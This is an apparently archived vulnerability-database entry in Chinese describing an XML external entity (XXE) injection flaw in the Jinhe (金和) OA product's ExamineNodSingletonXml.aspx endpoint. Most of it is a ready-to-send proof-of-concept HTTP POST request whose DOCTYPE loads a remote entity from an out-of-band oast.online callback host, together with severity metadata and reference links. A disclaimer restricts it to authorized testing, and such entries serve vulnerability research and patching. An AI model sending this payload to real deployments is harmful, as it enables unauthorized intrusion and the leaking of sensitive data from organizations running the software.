---
title: 金和OA ExamineNodSingletonXml.aspx 存在XML注入漏洞
cve: ''
severity: 高危
type: XML注入
vendor: 金和
product: 金和OA
published: '2025-10-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10297.html
biupoc_url: https://poc.biu.life/ti/wYu2xJRcmNkUX0hGw6uVW7L9MjA18BC_4o-Nr_ujEkNi0KvjNJ_EitiV01sUmx4ROh8ixFAwyNSuOxMRcwCthvAF6AIl6Yi4YNKdZdtHb94EwzqV-Q
references:
- https://mrxn.net/jswz/jhsoft-ExamineNodSingletonXml-xxe.html
- https://ddpoc.com/DVB-2025-10297.html
- https://cn-sec.com/archives/4607079.html
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/9
- https://www.gm7.org/archives/27275
---

# 金和OA ExamineNodSingletonXml.aspx 存在XML注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wYu2xJRcmNkUX0hGw6uVW7L9MjA18BC_4o-Nr_ujEkNi0KvjNJ_EitiV01sUmx4ROh8ixFAwyNSuOxMRcwCthvAF6AIl6Yi4YNKdZdtHb94EwzqV-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML注入
- **影响产品**：金和OA
- **收录日期**：2025-10-28
- **PoC 状态**：Public

## 描述

金和OA ExamineNodSingletonXml.aspx 存在XML注入漏洞，攻击者可构造恶意请求获取敏感信息。

## PoC

```http
POST /c6/Jhsoft.Web.examinenod/ExamineNodSingletonXml.aspx/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 168
User-Agent: Mozilla/5.0 (Kubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://d3vglcfmei5dln4e85a0onyj47uwt33ne.oast.online/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-examinenodsingletonxml-aspx-存在xml注入漏洞.http`](../../pocs/2025/2025_金和oa-examinenodsingletonxml-aspx-存在xml注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10297.html
- https://mrxn.net/jswz/jhsoft-ExamineNodSingletonXml-xxe.html
- https://ddpoc.com/DVB-2025-10297.html
- https://cn-sec.com/archives/4607079.html
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/9
- https://www.gm7.org/archives/27275
